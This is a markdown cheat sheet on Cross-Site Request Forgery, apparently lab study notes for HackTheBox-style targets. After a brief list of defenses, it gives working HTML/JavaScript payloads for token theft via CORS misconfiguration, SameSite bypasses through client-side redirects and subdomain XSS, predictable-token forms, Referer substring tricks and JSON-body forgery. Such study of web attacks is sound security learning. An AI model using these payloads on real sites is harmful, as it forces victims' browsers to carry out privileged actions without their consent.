# CSRF Exploitation

Cross-Site Request Forgery: an attacker page makes the victim's browser send a state-changing cross-origin request to a site the victim is authenticated to. The browser attaches the victim's cookies, so the action runs as the victim (e.g. `GET /promote?user=attacker`).

Defenses (see also `cors.md`):

- CSRF tokens: unpredictable per-request value, checked server-side, not delivered in a cookie.
- Origin / Referer header checks on state-changing requests.
- SameSite cookie: `none` (sent everywhere, needs `Secure`), `lax` (top-level GET/link only, default), `strict` (never cross-site).

---

## Bypass CSRF Token via CORS

If the app has a CORS misconfig (reflected origin + `ACAC: true`) and `SameSite=None`, read a fresh token cross-origin, then submit with it. All in the victim's session, so the token is valid.

```html
<script>
  // 1. read a valid CSRF token from the victim's session
  var xhr = new XMLHttpRequest();
  xhr.open('GET', 'https://bypassing-csrftokens.htb/profile.php', false);
  xhr.withCredentials = true; xhr.send();
  var doc = new DOMParser().parseFromString(xhr.responseText, 'text/html');
  var token = encodeURIComponent(doc.getElementById('csrf_token').value);

  // 2. send the state-changing request with it
  var req = new XMLHttpRequest();
  req.open('POST', 'https://bypassing-csrftokens.htb/profile.php', false);
  req.setRequestHeader('Content-type', 'application/x-www-form-urlencoded');
  req.withCredentials = true;
  req.send(`promote=htb-stdnt&csrf_token=${token}`);
</script>
```

---

## Bypassing SameSite

"Site" ignores port and subdomain (unlike "origin"), so `vulnerable.htb`, `sub.vulnerable.htb`, and `vulnerable.htb:9001` are all same-site; `http` vs `https` are not.

- `Lax`: cookies ride top-level GETs. If a state-changing endpoint accepts GET, SameSite is moot.
- `Strict`: chain a **client-side** redirect on the target (meta refresh / `document.location`), which counts as same-site, to a GET state-change endpoint. Server-side 3xx redirects do not work.

```html
<script>document.location = "https://vulnerablesite.htb/admin.php?user=htb-stdnt%26promote=htb-stdnt";</script>
```

- XSS on a subdomain is same-site, so an XSS there can fire the CSRF POST with cookies:

```html
<script>
  var r = new XMLHttpRequest();
  r.open('POST', 'https://vulnerablesite.htb/profile.php', false);
  r.setRequestHeader('Content-type', 'application/x-www-form-urlencoded');
  r.withCredentials = true; r.send('promote=htb-stdnt');
</script>
```

---

## Weak / Predictable Tokens

- Token not tied to the session: grab a valid one from your own session and reuse it in the victim's request.
- Predictable token (unix timestamp, counter, hash of username): guess/brute. Can't brute from JS under default Lax, so hardcode the guess in an auto-submitting form:

```html
<form method="GET" action="https://vulnerablesite.htb/profile.php">
  <input type="hidden" name="promote" value="htb-stdnt">
  <input type="hidden" name="csrf" value="1692981700">
</form>
<script>document.forms[0].submit();</script>
```

---

## Header-based Defense Bypass

Referer/Origin checked by substring only: host the payload at a URL containing the trusted string, e.g. `https://exploitserver.htb/somepath/vulnerablesite.htb`.

---

## CSRF with JSON Body

HTML forms can only send `application/x-www-form-urlencoded`, `text/plain`, or `multipart/form-data`. If the app parses the body as JSON without checking `Content-Type`, forge JSON with a `text/plain` form, using a dummy key to absorb the `=`:

```html
<form method="POST" action="https://vulnerablesite.htb/profile.php" enctype="text/plain">
  <input type="hidden" name='{"promote": "htb-stdnt", "dummykey' value='": "dummyvalue"}'>
</form>
<script>document.forms[0].submit();</script>
<!-- body: {"promote": "htb-stdnt", "dummykey=": "dummyvalue"} -->
```

If a CORS misconfig lets you set `Content-Type`, just send real `application/json` from JS instead.
